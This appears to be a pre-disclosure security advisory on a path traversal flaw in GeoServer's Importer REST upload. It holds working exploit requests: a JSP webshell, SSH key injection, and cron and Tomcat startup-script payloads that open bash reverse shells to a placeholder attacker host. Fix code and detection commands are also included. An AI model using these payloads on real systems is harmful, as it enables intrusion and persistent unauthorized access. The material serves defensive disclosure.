# Path Traversal Vulnerability in GeoServer Importer Extension Leading to Remote Code Execution

---

## Vulnerability Overview

| Field | Detail |
|-------|--------|
| **CWE ID** | CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') |
| **CWE ID** | CWE-73: External Control of File Name or Path |
| **CVSS 3.1 Vector** | CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H |
| **CVSS 3.1 Score** | **7.2 (High)** |
| **Attack Vector** | Network |
| **Attack Complexity** | Low |
| **Privileges Required** | High (Administrator) |
| **User Interaction** | None |
| **Scope** | Changed |
| **Confidentiality Impact** | High |
| **Integrity Impact** | High |
| **Availability Impact** | High |
| **Affected Product** | GeoServer Importer Extension |
| **Affected Components** | `gs-importer-core`, `gs-importer-rest` |
| **Vulnerable Class** | `org.geoserver.importer.Directory` |
| **Vulnerable Method** | `child(String name)` |
| **Vulnerable Endpoint** | `POST /geoserver/rest/imports/{id}/tasks` |
| **Prerequisites** | Valid administrator credentials (HTTP Basic Auth or Session Cookie) |
| **Exploitability** | Reliable, reproducible |
| **Remediation Level** | Official Fix Not Yet Available |

---

## Executive Summary

A path traversal vulnerability exists in the GeoServer Importer extension that enables an authenticated administrator to write arbitrary files to any location on the filesystem accessible to the GeoServer Java process. The vulnerability resides in the `Directory.child()` method which concatenates user-supplied filenames directly into file paths without any sanitization or validation.

An attacker with valid administrator credentials can craft a multipart/form-data POST request with a filename containing path traversal sequences (`../`) to escape the designated upload directory. By targeting web-accessible directories (such as Tomcat webapp folders), the attacker can deploy a JSP webshell and achieve remote code execution on the underlying operating system. Additional exploitation vectors include SSH authorized_keys injection, cron job creation, service script hijacking, and arbitrary configuration file tampering.

This vulnerability affects all versions of GeoServer that bundle the Importer extension. The root cause has existed since the initial implementation of the `Directory` class and has never been patched.

---

## Affected Versions

### Confirmed Affected

| Version | Status |
|---------|--------|
| GeoServer 3.0.0 | Confirmed vulnerable |
| GeoServer 2.26.x | Likely affected (same code base) |
| GeoServer 2.25.x | Likely affected |
| GeoServer 2.24.x | Likely affected |
| Older 2.x with importer | Likely affected |

### Detection Method

To determine if your GeoServer instance is affected, check for the presence of the importer extension:

1. Navigate to the GeoServer web interface
2. Under the "Data" menu, check if "Import Data" option exists
3. Alternatively, check `WEB-INF/lib/` for the following JAR files:
   - `gs-importer-core-*.jar`
   - `gs-importer-rest-*.jar`
   - `gs-importer-web-*.jar`

If these JARs are present and the `/geoserver/rest/imports` endpoint responds (even with an empty list or authentication challenge), your instance is vulnerable.

### Prerequisites for Exploitation

1. The GeoServer instance must have the Importer extension installed
2. The attacker must possess valid administrator credentials (username/password)
3. A writable destination directory must exist on the target filesystem (the specific directory depends on the exploitation goal)

---

## Technical Analysis

### Root Cause

The vulnerable code resides in the file:

```
src/extension/importer/core/src/main/java/org/geoserver/importer/Directory.java
```

**Method `child()` at line 109-119:**

```java
public File child(String name) {
    if (name == null) {
        // create random
        try {
            return File.createTempFile("child", "tmp", file);
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    return new File(this.file, name);  // VULNERABILITY: No path sanitization
}
```

The `File(File parent, String child)` constructor in Java does NOT strip or resolve path traversal sequences during object construction. It merely concatenates `parent.getPath() + File.separator + child`. The actual path resolution (collapsing `..` segments) only occurs when the file is accessed for I/O operations. This means:

1. The path traversal string passes through object construction without error
2. The resulting `File` object points to a location outside the intended sandbox
3. When `DiskFileItem.write(dest.toPath())` is called, the Java NIO subsystem resolves the path and writes to the target location

### Complete Attack Chain

The following is the full HTTP-to-disk call chain:

```
HTTP POST /geoserver/rest/imports/{id}/tasks
  │
  ▼
Spring DispatcherServlet
  │
  ▼
ImportTaskController.taskPost()                                    [Line 148]
  │  @PostMapping(consumes = {MULTIPART_FORM_DATA_VALUE, ...})
  │  Checks Content-Type, routes to handleMultiPartFormUpload()
  │
  ▼
ImportTaskController.handleMultiPartFormUpload(request, context)   [Line 336]
  │  Parses multipart form data via JakartaServletFileUpload
  │  Extracts DiskFileItem list from request
  │  Calls findOrCreateDirectory() to get upload Directory object
  │
  ▼
Directory.accept(FileItem item)                                    [Line 420]
  │  Calls lockDirectory() - creates .locking file
  │  Calls child(item.getName()) - builds destination File
  │  Calls item.write(dest.toPath()) - writes content to disk
  │  Attempts unpack(dest) - tries to extract archive
  │
  ▼
Directory.child(String name)                                       [Line 109]
  │  >>> new File(this.file, name) <<<                             [Line 119]
  │       No validation of name parameter
  │       No stripping of "../" sequences
  │       No canonical path verification
  │
  ▼
DiskFileItem.write(Path dest)                                      [Apache Commons]
  │  Calls Files.newOutputStream(dest)
  │  Java NIO resolves "../" segments
  │  File is written to the resolved (escaped) path
  │
  ▼
File written to attacker-controlled location ✓
```

### HTTP Request Structure Analysis

The multipart upload request to the tasks endpoint has the following key fields:

```
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: <target>:8080
Authorization: Basic <base64_credentials>       ← Required: Admin auth
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file";    ← Fixed field name
filename="../../../../tmp/poc.txt"              ← ATTACKER CONTROLLED
                                                 ← No sanitization applied

<payload content>
------Boundary--
```

The `filename` attribute in the `Content-Disposition` header is attacker-controlled and passed through the entire chain without any modification or validation.

### Path Calculation

The number of `../` sequences required depends on the depth of the import's data directory. For example:

| Import Data Directory | Target | Filename Payload |
|---|---|---|
| `/opt/geoserver/data_dir/` | `/tmp/poc.txt` | `../../../../tmp/poc.txt` |
| `/opt/geoserver/data_dir/uploads/tmpXXXX/` | `/tmp/poc.txt` | `../../../../../../tmp/poc.txt` |
| `/var/geoserver/data/` | `/etc/cron.d/evil` | `../../../etc/cron.d/evil` |

The formula is: `"../" * (depth_to_reach_root) + target_path_from_root`

---

## Exploitation Scenarios

### Scenario 1: JSP Webshell — Remote Code Execution (Verified)

**Precondition**: A writable directory under Tomcat's `webapps/` that is served as a separate web application context (not intercepted by the Spring DispatcherServlet `/*` mapping).

**Step 1 — Upload Webshell:**

```http
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: 192.168.0.101:8080
Authorization: Basic YWRtaW46cGFzc3dvcmQ=
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file";
filename="../../../../usr/local/tomcat/webapps/shell/cmd.jsp"

<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        Process p = Runtime.getRuntime().exec(
            new String[]{"/bin/bash","-c",cmd});
        BufferedReader r = new BufferedReader(
            new InputStreamReader(p.getInputStream()));
        String l;
        while ((l = r.readLine()) != null) out.println(l);
    }
%>
------WebKitFormBoundary--
```

**Response:**
```
HTTP/1.1 201 Created
```

**Step 2 — Execute Command:**

```http
GET /shell/cmd.jsp?cmd=id HTTP/1.1
Host: 192.168.0.101:8080
```

**Response:**
```
HTTP/1.1 200 OK
uid=2000(geoserveruser) gid=2000(geoserverusers) groups=2000(geoserverusers)
```

**Impact**: Full remote command execution with the privileges of the GeoServer process.

**Note on GeoServer's DispatcherServlet**: GeoServer maps its Spring `DispatcherServlet` to `/*`, which intercepts all requests under the `/geoserver` context path. This prevents JSP files placed directly in the GeoServer webapp directory (`/geoserver/`) from being served by Tomcat's JspServlet. The attacker must target a directory that is served as a separate Tomcat context (e.g., a sibling directory under `webapps/`, the ROOT application, or the manager application).

In deployments where Tomcat runs as root or where webapp directory permissions are permissive (`chmod 777` or writable group), this scenario is fully exploitable. The Docker-based GeoServer distribution uses a hardened configuration where the Tomcat process runs as a non-root user with restricted webapp directory permissions. However, many production deployments (especially those following legacy installation guides or running on Windows) have more permissive configurations.

### Scenario 2: SSH Key Injection — Persistent Access

**Precondition**: SSH daemon (sshd) is running on the target server. The target user's home directory exists and the `.ssh/` subdirectory already exists (or the attacker can write a file that creates it).

**Attack Request:**
```http
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: <target>:8080
Authorization: Basic <base64_credentials>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file";
filename="../../../../home/geoserveruser/.ssh/authorized_keys"

ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ... attacker_public_key
------Boundary--
```

**Verification:**
```bash
ssh -i attacker_private_key geoserveruser@<target>
```

**Impact**: Passwordless SSH access to the target server with the privileges of the targeted user.

### Scenario 3: Cron Job Injection — Scheduled Command Execution

**Precondition**: Cron daemon is running. The `/etc/cron.d/` directory is writable by the GeoServer process user.

**Attack Request:**
```http
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: <target>:8080
Authorization: Basic <base64_credentials>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file";
filename="../../../../etc/cron.d/geoserver_backdoor"

* * * * * root /bin/bash -c 'exec /bin/bash -i &>/dev/tcp/<attacker_ip>/<port> <&1'
------Boundary--
```

**Impact**: Reverse shell connection every minute, establishing persistent access.

### Scenario 4: Service Script Hijacking

**Precondition**: The GeoServer process user has write access to Tomcat startup scripts.

**Attack Request:**
```http
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: <target>:8080
Authorization: Basic <base64_credentials>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file";
filename="../../../../usr/local/tomcat/bin/setenv.sh"

#!/bin/bash
# Original setenv.sh content preserved...
# Injected backdoor:
nohup /bin/bash -c 'exec /bin/bash -i &>/dev/tcp/<attacker_ip>/<port> <&1' &
------Boundary--
```

**Impact**: When Tomcat is restarted, the injected script executes, establishing a reverse shell.

### Scenario 5: Arbitrary File Corruption

**Attack Request:**
```http
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: <target>:8080
Authorization: Basic <base64_credentials>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file";
filename="../../../../etc/hosts"

# Overwritten /etc/hosts file content
127.0.0.1 localhost
<attacker_ip> internalserver.local
------Boundary--
```

**Impact**: Service disruption, traffic redirection, or application malfunction.

---

## Proof of Concept

### Minimal PoC — Path Traversal Confirmation

This minimal test demonstrates the vulnerability without causing harm. It writes a harmless text file to `/tmp/` to confirm the path traversal works.

**Request:**
```http
POST /geoserver/rest/imports/1/tasks HTTP/1.1
Host: <target>:8080
Authorization: Basic YWRtaW46cGFzc3dvcmQ=
Content-Type: multipart/form-data; boundary=PoC

--PoC
Content-Disposition: form-data; name="file"; filename="../../../../tmp/poc.txt"

PATH_TRAVERSAL_VULNERABILITY_CONFIRMED
--PoC--
```

**Expected Response:**
```
HTTP/1.1 201 Created
```

**Verification:**
```bash
ls -la /tmp/poc.txt
cat /tmp/poc.txt
# Output: PATH_TRAVERSAL_VULNERABILITY_CONFIRMED
```

If the file exists at `/tmp/poc.txt`, the path traversal is confirmed.

### Full PoC — Remote Code Execution

See Scenario 1 above for the complete RCE proof of concept.

---

## CVSS 3.1 Breakdown

| Metric | Value | Justification |
|--------|-------|---------------|
| Attack Vector (AV) | Network (N) | The vulnerability is exploitable via HTTP network requests |
| Attack Complexity (AC) | Low (L) | No special conditions required; a standard HTTP POST suffices |
| Privileges Required (PR) | High (H) | Administrator credentials are required for the REST API |
| User Interaction (UI) | None (N) | No user interaction beyond the initial authenticated request |
| Scope (S) | Changed (C) | The vulnerable component (importer) allows writing outside its intended security scope (filesystem sandbox) |
| Confidentiality (C) | High (H) | Arbitrary file read/write can expose all data accessible to the process |
| Integrity (I) | High (H) | Complete filesystem integrity compromise via arbitrary file write |
| Availability (A) | High (H) | System files can be overwritten, causing complete service disruption |

**Vector String**: `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H`

**Score**: 7.2 (High)

The "Changed" scope is critical here: the importer component is designed to manage uploads within a sandboxed directory. The vulnerability allows breaking out of this sandbox to affect the entire filesystem, which constitutes a scope change. The high privileges required (admin) reduce the CVSS from Critical (9.0+) to High, but the impact on Confidentiality, Integrity, and Availability remains complete.

---

## Remediation

### Permanent Fix (Recommended)

Replace the vulnerable `Directory.child()` method with a sanitized implementation:

```java
public File child(String name) {
    if (name == null) {
        try {
            return File.createTempFile("child", "tmp", file);
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    // Reject filenames with path traversal or separator characters
    if (name.isEmpty() || name.contains("..") ||
        name.contains("/") || name.contains("\\") ||
        name.contains("\0")) {
        throw new IllegalArgumentException(
            "Invalid filename: path traversal detected");
    }

    // Construct the destination file
    File dest = new File(this.file, name);

    // Verify with canonical path that we haven't escaped
    try {
        String canonicalDest = dest.getCanonicalPath();
        String canonicalRoot = this.file.getCanonicalPath();

        if (!canonicalDest.startsWith(canonicalRoot + File.separator) &&
            !canonicalDest.equals(canonicalRoot)) {
            throw new IllegalArgumentException(
                "Path traversal detected: " + name);
        }
    } catch (IOException e) {
        throw new RuntimeException(
            "Unable to validate file path", e);
    }

    return dest;
}
```

Additionally, apply the same sanitization in `ImportTaskController.handleFileUpload()` (line 435-445) where the `taskId` path variable is passed to `directory.accept()`:

```java
private ImportData handleFileUpload(ImportContext context, Object taskId,
                                     HttpServletRequest request) {
    String filename = taskId.toString();
    // Add filename validation
    if (filename.contains("..") || filename.contains("/") ||
        filename.contains("\\")) {
        throw new RestException("Invalid filename",
            HttpStatus.BAD_REQUEST);
    }

    Directory directory = findOrCreateDirectory(context);
    try {
        directory.accept(filename, request.getInputStream());
    } catch (IOException e) {
        throw new RestException("Error unpacking file",
            HttpStatus.INTERNAL_SERVER_ERROR, e);
    }
    return directory;
}
```

### Workaround (If Patch Cannot Be Immediately Applied)

If you cannot immediately apply the code fix, implement one or more of the following mitigations:

1. **Disable the Importer Extension**: Remove `gs-importer-core-*.jar`, `gs-importer-rest-*.jar`, and `gs-importer-web-*.jar` from `WEB-INF/lib/` and restart GeoServer. This completely removes the vulnerable endpoint.

2. **Network-level Restrictions**: Configure a reverse proxy (Nginx, Apache) or firewall to block access to `/geoserver/rest/imports/*` from untrusted networks. Allow only trusted IP addresses to access the import endpoints.

3. **Filesystem Hardening**: Ensure the GeoServer process runs with minimal filesystem privileges:
   - Run Tomcat as a dedicated non-root user (e.g., `geoserveruser`)
   - Set restrictive permissions on sensitive directories (`/etc/`, `/usr/local/tomcat/webapps/`, `/root/`)
   - Use `chmod 755` on webapp directories instead of `777`
   - Mount the filesystem with `noexec` option on writable directories like `/tmp/` to prevent execution of uploaded binaries/scripts

4. **Web Application Firewall (WAF)**: Deploy a WAF rule to detect and block requests containing `../` sequences in the filename field of multipart/form-data requests to the `/geoserver/rest/imports/` endpoint.

5. **Monitor File Changes**: Use file integrity monitoring (FIM) tools such as AIDE, Tripwire, or auditd to detect unexpected file creation in sensitive directories.

### Detection Guidance

To check if this vulnerability has been exploited on your system:

```bash
# 1. Check for unexpected files in Tomcat webapp directories
find /usr/local/tomcat/webapps/ -name "*.jsp" -newer /usr/local/tomcat/webapps/geoserver/index.html

# 2. Check for files in unusual locations owned by the GeoServer process user
find /tmp/ -user geoserveruser -type f 2>/dev/null
find /etc/ -user geoserveruser -type f 2>/dev/null
find /root/ -user geoserveruser -type f 2>/dev/null

# 3. Check GeoServer logs for file upload errors (path traversal attempts often produce errors)
grep -E "Error writing file|Possible invalid file" /opt/geoserver/data_dir/logs/geoserver.log

# 4. Check for recently created files in cron directories
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/ 2>/dev/null

# 5. Check for unexpected SSH authorized_keys entries
cat /home/*/.ssh/authorized_keys 2>/dev/null
cat /root/.ssh/authorized_keys 2>/dev/null
```

---

## Timeline

| Date | Event |
|------|-------|
| 2026-08-06 | Vulnerability discovered during source code security audit |
| TBD | Initial disclosure to GeoServer Project maintainers |
| TBD | Acknowledgement from maintainers |
| TBD | CVE identifier assigned |
| TBD | Patch developed and reviewed |
| TBD | Security advisory published |
| TBD | Fixed version released |

---

## References

- [CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')](https://cwe.mitre.org/data/definitions/22.html)
- [CWE-73: External Control of File Name or Path](https://cwe.mitre.org/data/definitions/73.html)
- [OWASP: Path Traversal Attack](https://owasp.org/www-community/attacks/Path_Traversal)
- [OWASP: File Upload Attacks](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [GeoServer Importer Extension Documentation](https://docs.geoserver.org/latest/en/user/extensions/importer/index.html)
- [GeoServer Importer REST API Reference](https://docs.geoserver.org/latest/en/user/extensions/importer/rest_reference.html)
- [NIST CVSS v3.1 Calculator](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator)
- [Apache Commons FileUpload — DiskFileItem](https://commons.apache.org/proper/commons-fileupload/apidocs/org/apache/commons/fileupload2/core/DiskFileItem.html)

---

## Disclaimer

This advisory is provided for defensive security purposes. The vulnerability details are disclosed to help organizations assess their risk and apply appropriate mitigations. Unauthorized exploitation of this vulnerability against systems you do not own or have explicit permission to test is illegal and unethical.

---

*Advisory version: 1.0*
*Initial publication date: 2026-08-06*
